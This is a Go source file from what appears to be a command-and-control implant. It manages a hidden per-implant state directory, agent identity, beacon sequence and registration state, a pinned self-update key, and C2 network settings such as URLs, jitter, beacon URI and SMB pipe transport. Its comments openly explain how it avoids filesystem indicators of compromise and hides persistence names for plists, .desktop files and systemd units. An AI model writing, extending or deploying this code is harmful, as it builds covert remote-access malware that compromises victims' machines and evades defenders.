package main

import (
	"crypto/rand"
	"crypto/sha256"
	"encoding/hex"
	"fmt"
	"os"
	"path/filepath"
	"runtime"
	"strconv"
	"strings"
)

func registerOrGetUUID() string {
	uuidFile := getUUIDFilePath()
	if data, err := os.ReadFile(uuidFile); err == nil && len(data) > 0 {
		return strings.TrimSpace(string(data))
	}
	// Generate new using crypto/rand (RFC 4122 compliant)
	var buf [16]byte
	if _, err := rand.Read(buf[:]); err == nil {
		buf[6] = (buf[6] & 0x0f) | 0x40 // version 4
		buf[8] = (buf[8] & 0x3f) | 0x80 // variant 10
		newUUID := fmt.Sprintf("%08x-%04x-%04x-%04x-%012x",
			buf[0:4], buf[4:6], buf[6:8], buf[8:10], buf[10:16])
		// Regeneration on next start is an acceptable fallback for a failed
		// persist. Atomic + synced so a crash cannot leave a truncated id that
		// the next start would replace with a fresh identity.
		_ = writeStateFileAtomic(uuidFile, []byte(newUUID), 0o600, true)
		return newUUID
	}
	// Fallback (should never happen)
	newUUID := fmt.Sprintf("%08x-%04x-%04x-%04x-%012x",
		rng.Uint32(), rng.Uint32()&0xffff, rng.Uint32()&0xffff|0x4000,
		rng.Uint32()&0x3fff|0x8000, rng.Uint64())
	// Regeneration on next start is an acceptable fallback for a failed persist.
	_ = writeStateFileAtomic(uuidFile, []byte(newUUID), 0o600, true)
	return newUUID
}

// getUUIDFilePath returns a dedicated, agent-private path for UUID persistence.
// It MUST NOT reuse or overwrite system files (e.g. /var/lib/dbus/machine-id or
// the cfprefs plist): doing so corrupts host services and makes the agent UUID
// predictable. The UUID lives in a hidden subdirectory of the user cache dir.
func getUUIDFilePath() string {
	base, err := os.UserCacheDir()
	if err != nil || base == "" {
		if runtime.GOOS == "windows" {
			base = os.Getenv("LOCALAPPDATA")
		} else {
			base = os.Getenv("HOME")
		}
		if base == "" {
			base = "."
		}
	}
	dir := agentStateDir(base)
	_ = os.MkdirAll(dir, 0o700)
	return filepath.Join(dir, "agent.uuid")
}

// agentStateDir returns a per-implant, non-default data directory name. The
// static ".zshell" name is a trivial filesystem IOC; instead we derive a
// stable, unpredictable directory from the injected registration secret (or,
// as a fallback, other compile-time injected constants) so different implants
// use different directory names while remaining stable across restarts.
func agentStateDir(base string) string {
	seed := RegSecretStr
	if seed == "" {
		seed = C2URL + UserAgent + BeaconURI
	}
	sum := sha256.Sum256([]byte(seed))
	return filepath.Join(base, "."+hex.EncodeToString(sum[:])[:12])
}

// sanitizeLabel returns a filesystem/label-safe identifier derived from s by
// replacing any run of characters outside [A-Za-z0-9._-] with a single dot. It
// is used to turn the operator-controlled persistence prefix into valid plist
// labels, .desktop filenames and systemd unit names without shipping "zshell".
func sanitizeLabel(s string) string {
	var b strings.Builder
	prevDot := false
	for _, r := range s {
		if (r >= 'A' && r <= 'Z') || (r >= 'a' && r <= 'z') || (r >= '0' && r <= '9') || r == '.' || r == '_' || r == '-' {
			b.WriteRune(r)
			prevDot = false
		} else if !prevDot {
			b.WriteRune('.')
			prevDot = true
		}
	}
	out := b.String()
	if out == "" || out == "." {
		out = "agent"
	}
	return out
}

// getBeaconStateFilePath returns the persistence path for v2 protocol state
// (frame sequence, registration marker), stored alongside the identity key.
func getBeaconStateFilePath(name string) string {
	return filepath.Join(filepath.Dir(getUUIDFilePath()), name)
}

// loadBeaconState restores the persisted frame sequence and registration
// marker. The sequence must never go backwards or the server (which persists
// last_seq) would reject our frames as replays.
func loadBeaconState() {
	seqMu.Lock()
	defer seqMu.Unlock()
	cleanupStateTempFiles(filepath.Dir(getBeaconStateFilePath("beacon.seq")))
	if data, err := os.ReadFile(getBeaconStateFilePath("beacon.seq")); err == nil {
		if v, err := strconv.ParseUint(strings.TrimSpace(string(data)), 10, 64); err == nil {
			beaconSeq = v
		}
	}
	if data, err := os.ReadFile(getBeaconStateFilePath("registered")); err == nil {
		registered = strings.TrimSpace(string(data)) == "1"
		// Only "1" is a valid persisted true. A truncated/stale file that
		// reads as false stays "unknown" so the next persist removes it.
		registeredMarkerKnown = registered
		registeredMarkerPersisted = registered
	} else if os.IsNotExist(err) {
		registeredMarkerKnown = true
		registeredMarkerPersisted = false
	}
	// Update trust root: delivered once over the encrypted session via
	// config_push and persisted so self_update keeps verifying across restarts.
	if data, err := os.ReadFile(getBeaconStateFilePath("update.key")); err == nil {
		if k := strings.TrimSpace(string(data)); len(k) == 64 {
			updatePinnedPubKeyHex = k
		}
	}
}

// persistUpdatePubKey stores the pinned update public key next to the other
// beacon state, hidden on Windows like its siblings.
func persistUpdatePubKey(keyHex string) {
	_ = writeStateFileAtomic(getBeaconStateFilePath("update.key"), []byte(keyHex), 0o600, true)
}

// registeredMarkerKnown/Persisted track the last marker value successfully
// written, so the per-beacon persist does not rewrite an unchanged 1-byte file
// (and fsync) every frame. Guarded by seqMu.
var (
	registeredMarkerKnown     bool
	registeredMarkerPersisted bool
)

// persistBeaconState saves the current frame sequence and registration marker.
func persistBeaconState() {
	seqMu.Lock()
	seq := beaconSeq
	reg := registered
	markerKnown := registeredMarkerKnown
	markerPersisted := registeredMarkerPersisted
	seqMu.Unlock()
	// Sync before sending (the caller persists first) so the sequence cannot
	// silently regress after a power loss — a regression is recoverable via the
	// server's signed resync, but it costs a handshake and a rejected frame.
	_ = writeStateFileAtomic(getBeaconStateFilePath("beacon.seq"), []byte(strconv.FormatUint(seq, 10)), 0o600, true)
	if markerKnown && markerPersisted == reg {
		return
	}
	rp := getBeaconStateFilePath("registered")
	if err := writeRegistrationMarker(rp, reg); err != nil {
		return
	}
	seqMu.Lock()
	registeredMarkerKnown = true
	registeredMarkerPersisted = reg
	seqMu.Unlock()
}

// writeRegistrationMarker writes "1" while registered and removes the marker
// when the server asks for re-registration. Leaving the file behind made the
// next process start believe it was still registered.
func writeRegistrationMarker(path string, reg bool) error {
	if reg {
		return writeStateFileAtomic(path, []byte("1"), 0o600, false)
	}
	if err := os.Remove(path); err != nil && !os.IsNotExist(err) {
		return err
	}
	return nil
}

// reparseNetworkConfig re-derives the network-relevant runtime globals from the
// current *Str values. It is called after a server-delivered network config
// (config-over-wire) is applied so the changes take effect immediately. It only
// touches the network globals — EDR/SSH/mTLS init is not delivered dynamically
// and is intentionally left untouched.
func reparseNetworkConfig() {
	urls := splitC2URLList(C2URL)
	if len(urls) == 0 {
		urls = []string{C2URL}
	}
	c2URLsStore(urls, 0)
	var err error
	Interval, err = strconv.Atoi(IntervalStr)
	if err != nil || Interval < 1 {
		Interval = 10
	}
	Jitter, err = strconv.Atoi(JitterStr)
	if err != nil {
		Jitter = 20
	}
	if Jitter < 0 {
		Jitter = 0
	}
	if Jitter > 100 {
		Jitter = 100
	}
	SkipTLSVerify = strings.ToLower(SkipTLSVerifyStr) == "true" || SkipTLSVerifyStr == "1"
	BeaconURI = BeaconURIStr
	if BeaconURI == "" {
		BeaconURI = "/collect"
	}
	bt := BeaconTransportStr
	if bt == "" {
		bt = "http"
	}
	setBeaconTransport(bt)
	if id, perr := strconv.ParseUint(ListenerIDStr, 10, 32); perr == nil {
		ListenerID = uint(id)
	}
	smbPipeName = SMBPipeName
	if smbPipeName == "" {
		if getProtocol() == "smb" || strings.HasPrefix(C2URL, "smb://") {
			smbPipeName = strings.TrimPrefix(C2URL, "smb://")
		}
	}
}

// nextBeaconSeq allocates the next frame sequence number.
func nextBeaconSeq() uint64 {
	seqMu.Lock()
	defer seqMu.Unlock()
	beaconSeq++
	return beaconSeq
}
